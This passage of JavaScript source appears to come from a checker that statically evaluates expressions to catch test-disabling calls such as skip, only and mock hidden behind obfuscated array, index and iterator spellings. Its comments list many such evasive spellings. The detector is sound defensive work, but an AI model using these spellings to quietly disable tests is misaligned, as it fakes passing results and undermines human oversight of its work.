        'disconnect', 'send', 'on', 'once', 'emit',
        'addListener', 'removeListener', 'listeners',
        'binding', 'dlopen', 'mainModule', 'umask',
        'getuid', 'getgid', 'geteuid', 'getegid',
        'setuid', 'setgid', 'seteuid', 'setegid',
        'setgroups', 'getgroups', 'initgroups',
        'cpuUsage', 'resourceUsage', 'availableMemory',
        'constrainedMemory', 'sourceMapsEnabled',
        'report', 'allowedNodeEnvironmentFlags',
        'debugPort', 'traceDeprecation',
        'throwDeprecation', 'noDeprecation',
        'emitWarning', 'finalization', 'moduleLoadList',
        'permission', 'loadEnvFile', 'getActiveResourcesInfo'],
      'Object': ['assign', 'create', 'defineProperty',
        'defineProperties', 'entries', 'freeze',
        'fromEntries', 'getOwnPropertyDescriptor',
        'getOwnPropertyDescriptors',
        'getOwnPropertyNames', 'getOwnPropertySymbols',
        'getPrototypeOf', 'groupBy', 'hasOwn', 'is',
        'isExtensible', 'isFrozen', 'isSealed', 'keys',
        'preventExtensions', 'seal', 'setPrototypeOf',
        'values'],
      'Reflect': ['apply', 'construct',
        'defineProperty', 'deleteProperty', 'get',
        'getOwnPropertyDescriptor', 'getPrototypeOf',
        'has', 'isExtensible', 'ownKeys',
        'preventExtensions', 'set', 'setPrototypeOf'],
      'Array': ['from', 'fromAsync', 'isArray', 'of'],
      'String': ['fromCharCode', 'fromCodePoint',
        'raw'],
      'Number': ['parseInt', 'parseFloat', 'isNaN',
        'isFinite', 'isInteger', 'isSafeInteger',
        'MAX_VALUE', 'MIN_VALUE', 'NaN',
        'POSITIVE_INFINITY', 'NEGATIVE_INFINITY',
        'MAX_SAFE_INTEGER', 'MIN_SAFE_INTEGER',
        'EPSILON'],
      'Map': ['groupBy'],
      'require': ['resolve', 'cache', 'main',
        'extensions'],
      'Math': ['floor', 'ceil', 'round', 'trunc',
        'abs', 'sign', 'max', 'min', 'PI', 'E',
        'random', 'sqrt', 'pow', 'log', 'exp', 'sin',
        'cos', 'tan', 'hypot', 'fround', 'imul',
        'clz32'],
      'JSON': ['parse', 'stringify'],
      'console': ['log', 'error', 'warn', 'info',
        'debug', 'trace', 'dir', 'table', 'assert',
        'count', 'time', 'timeEnd', 'group',
        'groupEnd', 'clear']
    };
    const applyIn = (left, right) => {
      if (!isLit(left)) return UNKNOWN;
      const key = String(left.value);
      if (right.kind === 'array') {
        if (key === 'length') return lit(true);
        if (/^(0|[1-9]\d*)$/.test(key)) {
          const idx = Number(key);
          return lit(idx < right.elements.length &&
            right.elements[idx].kind !== 'hole');
        }
        return lit(ARRAY_PROTO_NAMES.has(key));
      }
      if (right.kind === 'object') {
        if (right.props.has(key)) return lit(true);
        if (right.props.has('__proto__')) {
          return UNKNOWN;
        }
        return lit(OBJECT_PROTO_NAMES.has(key));
      }
      if (right.kind === 'known') {
        if (right.name === 'globalThis' ||
            right.name === 'global') {
          return GLOBAL_NAMES.has(key) ||
              OBJECT_PROTO_NAMES.has(key)
            ? lit(true) : UNKNOWN;
        }
        const props = KNOWN_PROPS[right.name] || [];
        if (props.includes(key)) return lit(true);
        if (right.type === 'function' &&
            FUNCTION_PROTO_NAMES.has(key)) {
          return lit(true);
        }
        if (OBJECT_PROTO_NAMES.has(key)) {
          return lit(true);
        }
        return UNKNOWN;
      }
      if (right.kind === 'method') {
        return FUNCTION_PROTO_NAMES.has(key)
          ? lit(true) : UNKNOWN;
      }
      return UNKNOWN;
    };
    const applyInstanceof = (left, right) => {
      if (right.kind !== 'known') return UNKNOWN;
      const ctor = right.name;
      if (!['Array', 'Object', 'Function', 'String',
          'Number', 'Boolean', 'Map', 'Set',
          'WeakMap', 'WeakSet', 'WeakRef', 'Promise',
          'Date', 'RegExp', 'Error', 'Symbol',
          'BigInt', 'Proxy', 'Buffer', 'URL',
          'TextEncoder', 'TextDecoder'].includes(ctor)) {
        return UNKNOWN;
      }
      if (!right.viaGlobal && isDeclaredName(ctor)) {
        return UNKNOWN;
      }
      if (isLit(left)) return lit(false);
      if (left.kind === 'array') {
        return lit(ctor === 'Array' ||
          ctor === 'Object');
      }
      if (left.kind === 'object') {
        return lit(ctor === 'Object');
      }
      if (left.kind === 'method') {
        return lit(ctor === 'Function' ||
          ctor === 'Object');
      }
      if (left.kind === 'known') {
        if (ctor === 'Object') return lit(true);
        if (ctor === 'Function') {
          return lit(left.type === 'function');
        }
        return lit(false);
      }
      return UNKNOWN;
    };
    const applyBinary = (op, left, right) => {
      if (op === 'in') return applyIn(left, right);
      if (op === 'instanceof') {
        return applyInstanceof(left, right);
      }
      if (op === '&&') {
        const truthy = truthyOf(left);
        if (truthy === false) return left;
        if (truthy === true) return right;
        return UNKNOWN;
      }
      if (op === '||') {
        const truthy = truthyOf(left);
        if (truthy === true) return left;
        if (truthy === false) return right;
        return UNKNOWN;
      }
      if (op === '??') {
        if (isLit(left)) {
          return left.value === null ||
            left.value === undefined ? right : left;
        }
        if (left.kind === 'known' ||
            left.kind === 'method' ||
            left.kind === 'array' ||
            left.kind === 'object') return left;
        return UNKNOWN;
      }
      if (op === '===' || op === '!==') {
        const typeOf = (v) => isLit(v)
          ? typeof v.value
          : v.kind === 'known' ? v.type
          : v.kind === 'method' ? 'function'
          : v.kind === 'array' || v.kind === 'object'
            ? 'object' : null;
        let equal = null;
        if (isLit(left) && isLit(right)) {
          equal = left.value === right.value;
        } else if (left.kind === 'known' &&
            right.kind === 'known') {
          equal = left.name === right.name
            ? true
            : left.name.split('.')[0] !==
                right.name.split('.')[0] ? false : null;
        } else if (typeOf(left) && typeOf(right) &&
            typeOf(left) !== typeOf(right)) {
          equal = false;
        }
        if (equal === null) return UNKNOWN;
        return lit(op === '===' ? equal : !equal);
      }
      if (!isLit(left) || !isLit(right)) return UNKNOWN;
      try {
        switch (op) {
          case '==': return lit(left.value == right.value);
          case '!=': return lit(left.value != right.value);
          case '<': return lit(left.value < right.value);
          case '<=': return lit(left.value <= right.value);
          case '>': return lit(left.value > right.value);
          case '>=': return lit(left.value >= right.value);
          case '<<': return lit(left.value << right.value);
          case '>>': return lit(left.value >> right.value);
          case '>>>': return lit(left.value >>> right.value);
          case '+': return lit(left.value + right.value);
          case '-': return lit(left.value - right.value);
          case '*': return lit(left.value * right.value);
          case '/': return lit(left.value / right.value);
          case '%': return lit(left.value % right.value);
          case '**': return lit(left.value ** right.value);
          case '&': return lit(left.value & right.value);
          case '|': return lit(left.value | right.value);
          case '^': return lit(left.value ^ right.value);
          default: return UNKNOWN;
        }
      } catch {
        return UNKNOWN;
      }
    };
    const parseBinary = (minPrec) => {
      let left = parseUnary();
      for (;;) {
        const t = peek();
        // Round-27 متوسط: in/instanceof are the
        // relational operators spelled as words.
        const wordOp = t.type === 'ident' &&
            (t.raw === 'in' || t.raw === 'instanceof')
          ? t.raw : null;
        const opName = wordOp || (t.type === 'op'
          ? t.op : null);
        if (!opName || !(opName in PRECEDENCE) ||
            PRECEDENCE[opName] < minPrec) {
          return left;
        }
        const op = wordOp ? (take(), wordOp)
          : take().op;
        const right = parseBinary(
          op === '**' ? PRECEDENCE[op]
            : PRECEDENCE[op] + 1);
        left = applyBinary(op, left, right);
      }
    };
    const parseTernary = () => {
      const cond = parseBinary(1);
      if (!atOp('?')) return cond;
      take();
      const thenValue = parseTernary();
      expectOp(':');
      const elseValue = parseTernary();
      const truthy = truthyOf(cond);
      if (truthy === true) return thenValue;
      if (truthy === false) return elseValue;
      return UNKNOWN;
    };
    const parseComma = () => {
      let value = parseTernary();
      while (atOp(',')) {
        take();
        value = parseTernary();
      }
      return value;
    };
    try {
      const value = parseComma();
      if (peek().type !== 'eof') return null;
      return isLit(value) ? value : null;
    } catch {
      return null;
    }
  };
  // A literal scalar operand/index/argument, evaluated
  // as the runtime evaluates it: a numeric spelling
  // (0.0, +0, -0, 0x0, 1e0, legacy octal), a string/
  // template literal read back from the source (with
  // a unary sign it is the number it converts to),
  // true/false/null/undefined/NaN/Infinity, a BigInt.
  // Null when the part is not a literal scalar.
  const literalScalar = (part) => {
    // A part carrying a string/template literal in
    // the source is read by the expression evaluator
    // whole: blanked, '1' - 1 trims to the -1 it is
    // not, and '1' + 0 to the +0 it is not.
    const srcPart = partSource(part);
    if (srcPart !== null && /['"`]/.test(srcPart)) {
      return evaluateLiteralExpr(part);
    }
    const trimmed = part.text.trim();
    if (trimmed === 'true' || trimmed === 'false') {
      return { kind: 'boolean', value: trimmed === 'true' };
    }
    if (trimmed === 'null') return { kind: 'null', value: null };
    if (trimmed === 'undefined') {
      return { kind: 'undefined', value: undefined };
    }
    if (trimmed === 'NaN') return { kind: 'number', value: NaN };
    if (trimmed === 'Infinity' || trimmed === '+Infinity') {
      return { kind: 'number', value: Infinity };
    }
    if (trimmed === '-Infinity') {
      return { kind: 'number', value: -Infinity };
    }
    if (/^[+-]?\d[\d_]*n$/.test(trimmed)) {
      return { kind: 'bigint',
        value: trimmed.replace(/_/g, '').slice(0, -1) };
    }
    const numeric = /^[+-]?(?:0[xX][0-9a-fA-F_]+|0[bB][01_]+|0[oO][0-7_]+|(?:\d[\d_]*)?\.\d[\d_]*(?:[eE][+-]?\d+)?|\d[\d_]*(?:\.\d[\d_]*)?(?:[eE][+-]?\d+)?)$/
      .test(trimmed);
    if (numeric) {
      const clean = trimmed.replace(/_/g, '');
      // Legacy octal: 010 is 8 where it parses at all
      // (sloppy mode); Number('010') would read 10.
      const legacy = /^([+-]?)0([0-7]+)$/.exec(clean);
      return { kind: 'number', value: legacy
        ? (legacy[1] === '-' ? -1 : 1) *
          parseInt(legacy[2], 8)
        : Number(clean) };
    }
    if (/^\(.*\)$/s.test(trimmed) &&
        isWholeWrapped(trimmed)) {
      // A parenthesized literal: ('0'), ((0.0)). The
      // whole-wrap check keeps (0).toString() for the
      // expression evaluator below (round-26).
      const lead = part.text.length -
        part.text.trimStart().length;
      const inner = { text: part.text.slice(lead + 1,
          lead + trimmed.length - 1),
        at: part.at + lead + 1 };
      return literalScalar(inner);
    }
    if (/^[\s+\-()]*$/.test(part.text)) {
      // A blanked string/template literal, possibly
      // signed/parenthesized/concatenated: '0', +'01',
      // -'0', ('0' + ''). The joined literal value is
      // read back from the source; a '-' with more
      // than one literal body is subtraction, not a
      // signed literal, and is left alone.
      const src = partSource(part);
      if (src === null) return null;
      const value = literalPartsValue(src);
      if (value === null) return null;
      const signs = part.text.replace(/[\s()]/g, '');
      if (signs.includes('-') &&
          literalBodies(src).length > 1) {
        return null;
      }
      if (signs === '') return { kind: 'string', value };
      const minus = (signs.match(/-/g) || []).length % 2;
      return { kind: 'number',
        value: (minus ? -1 : 1) * Number(value) };
    }
    // Round-25 متوسط 1: compound literal expressions
    // (arithmetic/ternary/typeof-known) evaluate to
    // the scalar they select with.
    return evaluateLiteralExpr(part);
  };
  // The array index a literal bracket key selects, or
  // null: only a canonical index spelling selects an
  // element ([test]['00'] and [test][0.5] are
  // undefined and throw on .skip, they do not
  // disable), while [test][0.0]/['0']/[+0]/[-0] are
  // element 0 exactly as [test][0] is.
  const literalIndex = (part) => {
    const scalar = literalScalar(part);
    if (!scalar) return null;
    const key = scalar.kind === 'bigint'
      ? String(BigInt(scalar.value))
      : String(scalar.value);
    if (!/^(0|[1-9]\d*)$/.test(key)) return null;
    const k = Number(key);
    return k < 4294967295 ? k : null;
  };
  // ToIntegerOrInfinity of a literal argument (at /
  // slice / splice kin): at('0') and at(0.5) select
  // element 0, at('x')/at(null)/at() likewise, at
  // (true) element 1. `empty` is the value of an
  // omitted argument; undefined (the value, not the
  // sentinel) when the argument is not a literal —
  // a BigInt argument throws at runtime and selects
  // nothing, so it is not a literal here either.
  const literalInteger = (part, empty) => {
    if (part.text.trim() === '' &&
        (partSource(part) === null ||
         partSource(part).trim() === '')) {
      return empty;
    }
    const scalar = literalScalar(part);
    if (!scalar || scalar.kind === 'bigint') {
      return undefined;
    }
    const num = Number(scalar.value);
    if (Number.isNaN(num)) return 0;
    return Math.trunc(num);
  };
  // literalInteger with an explicit-undefined default:
  // slice(0, undefined) / flat(undefined) /
  // copyWithin(0, 0, undefined) take the method's
  // default (length / depth 1), not ToInteger's 0.
  const literalIntegerDefault = (part, fallback) => {
    if (!part) return fallback;
    const scalar = literalScalar(part);
    if (scalar && scalar.kind === 'undefined') {
      return fallback;
    }
    return literalInteger(part, fallback);
  };
  // Is the part one whole bracketed literal/expression
  // ([…], {…}, (…)) with nothing after its close?
  const isWholeWrapped = (trimmed) => {
    const pairs = { '(': ')', '[': ']', '{': '}' };
    if (!pairs[trimmed[0]] || trimmed[trimmed.length - 1] !== pairs[trimmed[0]]) {
      return false;
    }
    const stack = [];
    for (let i = 0; i < trimmed.length; i++) {
      const c = trimmed[i];
      if (pairs[c]) stack.push(pairs[c]);
      else if (c === ')' || c === ']' || c === '}') {
        if (stack.pop() !== c) return false;
        if (stack.length === 0 && i !== trimmed.length - 1) {
          return false;
        }
      }
    }
    return stack.length === 0;
  };
  // A selected value that can stand bare before the
  // member/call that followed the wrap: an atom/
  // member chain, a literal, a whole array/object/
  // parenthesized expression, a regex literal, or an
  // assignment of one of those (x = test, whose .skip
  // binds to the assigned value). Anything else
  // (0 && test, () => test, x + test) is wrapped in
  // parentheses by the edit, so the following member
  // binds to the whole value as it did originally.
  const isKeepable = (part) => {
    const trimmed = part.text.trim();
    if (trimmed === '') {
      const src = partSource(part);
      return src !== null && src.trim() !== '';
    }
    if (isAtom(trimmed)) return true;
    // A simple literal stands bare; a compound literal
    // expression (0 && test, typeof test, 1 - 1) does
    // not — bare, the following member would bind to
    // its last operand, so it is re-parenthesized.
    if (literalScalar(part) &&
        (/^(?:[+-]\s*)?(?:\d[\d_]*(?:\.\d*)?(?:[eE][+-]?\d+)?n?|0[xX][0-9a-fA-F_]+n?|0[bB][01_]+n?|0[oO][0-7_]+n?|\.\d+(?:[eE][+-]?\d+)?|true|false|null|undefined|NaN|Infinity)$/
          .test(trimmed) ||
         /^[\s+\-()]+$/.test(part.text))) {
      return true;
    }
    if ((trimmed[0] === '[' || trimmed[0] === '{' || trimmed[0] === '(') &&
        isWholeWrapped(trimmed)) {
      return true;
    }
    const assign = /^[A-Za-z_$][\w$]*\s*=(?![=>])\s*/
      .exec(trimmed);
    if (assign) {
      const lead = part.text.length -
        part.text.trimStart().length;
      return isKeepable({
        text: part.text.slice(lead + assign[0].length),
        at: part.at + lead + assign[0].length
      });
    }
    return false;
  };
  // An executed subexpression that may be blanked by
  // an unwrap without hiding disabling surface: a
  // literal, a plain reference carrying no disabling
  // member word, an array/object literal of inert
  // values, a parenthesized/logical/comma/negated
  // inert value, an assignment of a literal. A call,
  // a require, an update/delete/new/await, or a
  // disabling member reference is never inert — an
  // unwrap that would blank one is refused instead,
  // so [test.skip('x'), foo][1] and (test.skip('x'),
  // foo) keep the disabling call where the scans
  // read it, exactly as spelled.
  const isInertExpr = (part, depth) => {
    if ((depth || 0) > 8) return false;
    const trimmed = part.text.trim();
    if (trimmed === '') {
      const src = partSource(part);
      return src === null || src.trim() === '' ||
        literalScalar(part) !== null ||
        /^\/[^/*]/.test(src.trim());
    }
    if (literalScalar(part)) return true;
    if (/\b(?:skip|todo|only|mock|constructor|eval|Function|exit|kill|abort|assign|defineProperty|defineProperties|fromCharCode|fromCodePoint)\b/
        .test(trimmed)) {
      return false;
    }
    if (part.text.includes('${')) {
      // Round-32 متوسط 1: a template literal is
      // inert exactly when every interpolation it
      // executes is — the static text is blanked
      // prose, the ${…} code is not. A tagged
      // template is a call and refuses here.
      const firstAt = part.text.indexOf('${');
      const tagWord =
        /([A-Za-z_$][\w$]*)\s*$/
          .exec(part.text.slice(0, firstAt));
      if (tagWord && !['return', 'typeof', 'void',
          'delete', 'new', 'in', 'of', 'instanceof',
          'case', 'throw', 'yield', 'await', 'else',
          'do'].includes(tagWord[1])) {
        return false;
      }
      let replaced = '';
      let idx = 0;
      let templateOk = true;
      while (idx < part.text.length) {
        const at = part.text.indexOf('${', idx);
        if (at === -1) {
          replaced += part.text.slice(idx);
          break;
        }
        replaced += part.text.slice(idx, at);
        let braceDepth = 1;
        let j = at + 2;
        while (j < part.text.length &&
            braceDepth > 0) {
          if (part.text[j] === '{') braceDepth++;
          else if (part.text[j] === '}') {
            braceDepth--;
            if (braceDepth === 0) break;
          }
          j++;
        }
        if (braceDepth !== 0 ||
            !isInertExpr({
              text: part.text.slice(at + 2, j),
              at: part.at + at + 2
            }, (depth || 0) + 1)) {
          templateOk = false;
          break;
        }
        replaced += '0';
        idx = j + 1;
      }
      if (templateOk) {
        return isInertExpr({ text: replaced,
          at: part.at }, (depth || 0) + 1);
      }
      return false;
    }
    if (/^[A-Za-z_$][\w$]*(?:\s*\.\s*[A-Za-z_$][\w$]*|\s*\[(?:\s|\d)*\])*$/
        .test(trimmed)) {
      return true;
    }
    const lead = part.text.length -
      part.text.trimStart().length;
    const subPart = (offset, length) => ({
      text: part.text.slice(lead + offset,
        length === undefined
          ? undefined : lead + offset + length),
      at: part.at + lead + offset
    });
    if (trimmed.startsWith('...')) {
      return isInertExpr(subPart(3), (depth || 0) + 1);
    }
    if ((trimmed[0] === '[' || trimmed[0] === '{') &&
        isWholeWrapped(trimmed)) {
      const inside = subPart(1, trimmed.length - 2);
      return splitParts(inside.text, inside.at)
        .every((entry) => {
          const entryText = entry.text.trim();
          if (entryText === '') return true;
          if (trimmed[0] === '[') {
            return isInertExpr(entry, (depth || 0) + 1);
          }
          const colon = entry.text.indexOf(':');
          if (colon === -1) {
            return /^[A-Za-z_$][\w$]*$/.test(entryText);
          }
          const keyText = entry.text.slice(0, colon)
            .trim();
          const keyInert =
            /^[A-Za-z_$][\w$]*$/.test(keyText) ||
            /^\d+(?:\.\d+)?$/.test(keyText) ||
            keyText === '' ||
            (keyText[0] === '[' &&
             isWholeWrapped(keyText) &&
             isInertExpr({
               text: entry.text.slice(
                 entry.text.indexOf('[') + 1,
                 entry.text.lastIndexOf(']', colon)),
               at: entry.at + entry.text.indexOf('[') + 1
             }, (depth || 0) + 1));
          return keyInert && isInertExpr({
            text: entry.text.slice(colon + 1),
            at: entry.at + colon + 1
          }, (depth || 0) + 1);
        });
    }
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return isInertExpr(subPart(1, trimmed.length - 2),
        (depth || 0) + 1);
    }
    const logical = splitOps(part.text, part.at);
    if (logical) {
      return logical.parts.every((p) =>
        isInertExpr(p, (depth || 0) + 1));
    }
    if (!part.text.includes(';')) {
      const comma = splitParts(part.text, part.at);
      if (comma.length > 1) {
        return comma.every((p) =>
          isInertExpr(p, (depth || 0) + 1));
      }
    }
    const unary = /^(?:!|~|\+|-)\s*/.exec(trimmed) ||
      /^(?:typeof|void)\s+/.exec(trimmed);
    if (unary) {
      return isInertExpr(subPart(unary[0].length),
        (depth || 0) + 1);
    }
    const assign = /^[A-Za-z_$][\w$]*\s*=(?![=>])\s*/
      .exec(trimmed);
    if (assign) {
      return literalScalar(subPart(assign[0].length)) !==
        null;
    }
    // Arithmetic/comparison of literals and plain
    // references, with no call, assignment, update,
    // or member word the check above refused.
    return !/[()[\]{};?:]/.test(trimmed) &&
      !/=>|\+\+|--|=(?![=])/.test(trimmed) &&
      !/\b(?:new|delete|await|yield|in|instanceof)\b/
        .test(trimmed) &&
      /^[A-Za-z0-9_$.\s+\-*/%<>=!&|^~]+$/.test(trimmed);
  };
  const selectSpan = (parts, kind, k) => {
    let idx;
    if (kind === 'index') idx = k;
    else if (kind === 'at') idx = k < 0 ? parts.length + k : k;
    else if (kind === 'pop') idx = parts.length - 1;
    else idx = 0; // shift
    if (idx < 0 || idx >= parts.length) return null;
    const part = parts[idx];
    if (isHole(part)) return null;
    const trimmed = part.text.trim();
    const spread = /^\.\.\.\s*\[/.exec(trimmed);
    if (spread && trimmed.endsWith(']')) {
      // [...[a, b]][1] selects b, [...[a, b]].pop()
      // likewise; a spread of a named array is
      // dataflow and is left alone.
      const openAt = part.at +
        part.text.indexOf('[', part.text.indexOf('...'));
      const inner = elementList(
        text.slice(openAt + 1, part.at +
          part.text.trimEnd().length - 1), openAt + 1);
      return selectSpan(inner, kind, k);
    }
    if (trimmed.startsWith('...')) {
      // Round-27 متوسط: [...new Set([test])][0] /
      // [...[test].values()][0] select from the
      // literal iterator's elements the same way.
      const lead = part.text.length -
        part.text.trimStart().length;
      const iterable = literalIterableParts({
        text: part.text.slice(lead + 3),
        at: part.at + lead + 3
      }, 0);
      if (iterable &&
          iterable.extras.every((extra) =>
            isInertExpr(extra))) {
        return selectSpan(iterable.parts, kind, k);
      }
      return null;
    }
    const span = keepSpan(part);
    span.part = part;
    if (!isKeepable(part)) span.wrap = true;
    // A synthetic element (the index half of an
    // entries() pair, a keys() value): its kept
    // character is rewritten to the digit it stands
    // for, so 0.skip stays the throwing read it is.
    if (part.replacementChar) {
      span.replacements = [
        { at: span.start, char: part.replacementChar }
      ];
    }
    return span;
  };
  const flattenParts = (parts) => {
    const out = [];
    for (const part of parts) {
      const trimmed = part.text.trim();
      const arrayAt = trimmed.startsWith('[')
        ? part.at + part.text.indexOf('[')
        : /^\.\.\.\s*\[/.test(trimmed)
          ? part.at + part.text.indexOf('[',
              part.text.indexOf('...'))
          : -1;
      if (arrayAt !== -1 && trimmed.endsWith(']')) {
        out.push(...elementList(text.slice(arrayAt + 1,
          part.at + part.text.trimEnd().length - 1),
          arrayAt + 1));
      } else if (trimmed.startsWith('...')) {
        // Round-27 متوسط: a spread of a literal
        // iterator flattens to its elements.
        const lead = part.text.length -
          part.text.trimStart().length;
        const iterable = literalIterableParts({
          text: part.text.slice(lead + 3),
          at: part.at + lead + 3
        }, 0);
        if (iterable &&
            iterable.extras.every((extra) =>
              isInertExpr(extra))) {
          out.push(...iterable.parts);
        } else {
          out.push(part);
        }
      } else {
        out.push(part);
      }
    }
    return out;
  };
  // Round-28 متوسط: the tail of a literal iterator
  // expression — .next().value, .toArray() composed
  // with a selection, and the identity/helper steps
  // between them ([Symbol.iterator]() returns the
  // iterator itself, drop(n)/take(n) slice its
  // elements with their real semantics; a negative
  // or undefined limit throws at runtime and
  // refuses). Arguments the unwrap blanks must be
  // inert. memberNameAfter/callArgsAfter are
  // defined below; these run only from the pass
  // loop, after every helper exists.
  const memberCallAfter = (pos, matches, names) => {
    const member = memberNameAfter(pos, matches);
    if (!member || !names.includes(member.name)) {
      return null;
    }
    const call = callArgsAfter(member.end, matches);
    if (!call) return null;
    return { name: member.name, args: call.args,
      end: call.end };
  };
  const symbolIteratorCallAfter = (pos, matches) => {
    const head =
      /^\s*(?:\?\.\s*)?\[\s*(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Symbol\s*(?:(?:\?\.\s*|\.\s*)iterator|\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*\]/
        .exec(text.slice(pos, pos + 96));
    if (!head) return null;
    if (!head[1] && isDeclaredName('Symbol')) {
      return null;
    }
    if (head[0].lastIndexOf('[') >
        head[0].indexOf('Symbol')) {
      // Symbol['iterator']: the key is a blanked
      // string literal, read back from the source;
      // the decoded pass cannot and refuses.
      if (!sourceText ||
          !literalBodies(sourceText.slice(
            pos, pos + head[0].length))
            .includes('iterator')) {
        return null;
      }
    }
    const call = callArgsAfter(pos + head[0].length,
      matches);
    if (!call ||
        !call.args.every((arg) => isInertExpr(arg))) {
      return null;
    }
    return call.end;
  };
  const iteratorTailAfter = (pos, matches) => {
    let cursor = pos;
    const ops = [];
    for (let step = 0; step < 8; step++) {
      const symbolEnd =
        symbolIteratorCallAfter(cursor, matches);
      if (symbolEnd !== null) {
        cursor = symbolEnd;
        continue;
      }
      const member = memberCallAfter(cursor, matches,
        ['next', 'toArray', 'drop', 'take']);
      if (!member) return null;
      if (member.name === 'drop' ||
          member.name === 'take') {
        if (member.args.length !== 1) return null;
        const scalar = literalScalar(member.args[0]);
        const n = literalInteger(member.args[0],
          undefined);
        if (!scalar || scalar.kind === 'undefined' ||
            n === undefined || n < 0) {
          return null;
        }
        ops.push({ name: member.name, n });
        cursor = member.end;
        continue;
      }
      if (!member.args.every((arg) =>
          isInertExpr(arg))) {
        return null;
      }
      const transform = (parts) => {
        let out = parts;
        for (const op of ops) {
          out = op.name === 'drop'
            ? out.slice(op.n) : out.slice(0, op.n);
        }
        return out;
      };
      if (member.name === 'toArray') {
        const ext = extractionAfter(member.end,
          matches);
        if (!ext) return null;
        return { kind: 'array', end: ext.end, ext,
          transform };
      }
      const valueMember = memberNameAfter(member.end,
        matches);
      if (!valueMember ||
          valueMember.name !== 'value') {
        return null;
      }
      return { kind: 'next', end: valueMember.end,
        transform };
    }
    return null;
  };
  // A selection applied to an array literal ending
  // just before `pos`: [k] with k spelled as any
  // literal of the same index, .at(k) likewise,
  // .pop()/.shift(), or .slice/.flat/.concat/
  // .reverse/.toReversed/.splice/.toSpliced composed
  // with one of those, each with its real element
  // semantics. Returns the end offset and a
  // pick(parts) -> span|null, or null. Arguments
  // that would be blanked by the unwrap must be
  // literal/plain references, so a disabling call
  // hiding in an argument is never blanked away.
  const extractionAfter = (pos, matches) => {
    // A literal-iterator tail as an extraction:
    // transform maps the receiver's elements to the
    // iterator's elements (values identity, keys
    // synthetic indices, entries [index, value]
    // pairs); a next().value landing on a pair must
    // continue into a selection on the pair, whose
    // index half is a synthetic 0 (selecting it, or
    // the pair alone, throws on .skip exactly as
    // spelled and stays green).
    const iteratorExtraction = (tail, transform,
        pairs) => {
      if (!tail) return null;
      if (tail.kind === 'array') {
        return { end: tail.end, kind: 'method',
          pick: (parts) => tail.ext.pick(
            tail.transform(transform(parts))) };
      }
      let pairNext = null;
      if (pairs) {
        pairNext = extractionAfter(tail.end, matches);
        if (!pairNext) return null;
      }
      return { end: pairNext ? pairNext.end : tail.end,
        kind: 'method',
        pick: (parts) => {
          const transformed =
            tail.transform(transform(parts));
          if (transformed.length === 0) return null;
          return pairs
            ? pairNext.pick(
                transformed[0].pairParts)
            : selectSpan(transformed, 'index', 0);
        } };
    };
    const rest = text.slice(pos, pos + 96);
    const bracketHead = /^\s*(?:\?\.\s*)?\[/.exec(rest);
    if (bracketHead) {
      const openBracket = pos + bracketHead[0].length - 1;
      const closeBracket = matches.get(openBracket);
      if (closeBracket === undefined ||
          closeBracket - pos > 128) {
        return null;
      }
      const k = literalIndex({
        text: text.slice(openBracket + 1, closeBracket),
        at: openBracket + 1
      });
      if (k === null) {
        // Round-28 متوسط: [test][Symbol.iterator]()
        // .next().value / .toArray()[0] — the
        // iterator call on the literal itself.
        const symbolEnd =
          symbolIteratorCallAfter(pos, matches);
        if (symbolEnd === null) return null;
        return iteratorExtraction(
          iteratorTailAfter(symbolEnd, matches),
          (parts) => parts, false);
      }
      return { end: closeBracket + 1, kind: 'index', k,
        pick: (parts) => selectSpan(parts, 'index', k) };
    }
    const m = /^\s*(?:\?\.\s*|\.\s*)(at|pop|shift|slice|flat|concat|toReversed|reverse|splice|toSpliced|toSorted|sort|copyWithin|with|fill|entries|values|keys)\s*(?:\?\.\s*)?\(/
      .exec(rest);
    if (!m) return null;
    const openParen = pos + m[0].length - 1;
    const closeParen = matches.get(openParen);
    if (closeParen === undefined) return null;
    const method = m[1];
    const argsText = text.slice(openParen + 1, closeParen);
    const argsSource = sourceText
      ? sourceText.slice(openParen + 1, closeParen) : null;
    let argParts = (argsText.trim() === '' &&
        (argsSource === null || argsSource.trim() === ''))
      ? []
      : splitParts(argsText, openParen + 1);
    if (argParts.length > 1 &&
        argParts[argParts.length - 1].text.trim() === '' &&
        (partSource(argParts[argParts.length - 1]) === null ||
         partSource(argParts[argParts.length - 1])
           .trim() === '')) {
      argParts = argParts.slice(0, -1); // trailing comma
    }
    const isPlainRef = (part) =>
      /^[A-Za-z_$][\w$]*(?:\s*\.\s*[A-Za-z_$][\w$]*|\s*\[(?:\s|\d)*\])*$/
        .test(part.text.trim());
    const isInertArg = (part) =>
      literalScalar(part) !== null || isPlainRef(part);
    // An inserted/concatenated element whose text may
    // be blanked when another element is selected:
    // a literal, a plain reference, a require call
    // (kept visible when it is the selected element),
    // or an array/object literal carrying no call.
    const isInertItem = (part) => {
      const trimmed = part.text.trim();
      // A blanked string/template/regex literal
      // element is inert where it sits (round-33:
      // spelled Array.prototype text copies it as
      // the spaces it stripped to).
      if (trimmed === '') return true;
      if (isInertArg(part)) return true;
      if (/^require\s*\(/.test(trimmed) && isAtom(trimmed)) return true;
      return (trimmed[0] === '[' || trimmed[0] === '{') &&
        isWholeWrapped(trimmed) && !trimmed.includes('(');
    };
    if (method === 'at' || method === 'pop' ||
        method === 'shift') {
      if (!argParts.every(isInertArg)) return null;
      if (method !== 'at') {
        return { end: closeParen + 1, kind: method, k: 0,
          pick: (parts) => selectSpan(parts, method, 0) };
      }
      if (argParts.length > 1) return null;
      const k = argParts.length === 0
        ? 0 : literalInteger(argParts[0], 0);
      if (k === undefined) return null;
      return { end: closeParen + 1, kind: 'at', k,
        pick: (parts) => selectSpan(parts, 'at', k) };
    }
    if (method === 'entries' || method === 'values' ||
        method === 'keys') {
      // Round-25 متوسط 1: iterator extraction —
      // [test].entries().next().value[1].skip (the
      // pair's value half), and its values()/keys()
      // kin on assert/process/Reflect
      // ([assert].values().next().value.ok = …).
      // Round-28 متوسط: the same iterator read by
      // toArray() composed with a selection
      // ([test].values().toArray()[0].skip,
      // [test].entries().toArray()[0][1].skip), by
      // [Symbol.iterator]() identity, and by
      // drop/take helpers — one tail reader for all.
      if (!argParts.every(isInertArg)) return null;
      const transform = method === 'values'
        ? (parts) => parts
        : method === 'keys'
          ? (parts) => parts.map(() => ({
              text: '0', at: pos,
              replacementChar: '0' }))
          : (parts) => parts.map((part) => pairPart(
              { text: '0', at: pos,
                replacementChar: '0' }, part));
      return iteratorExtraction(
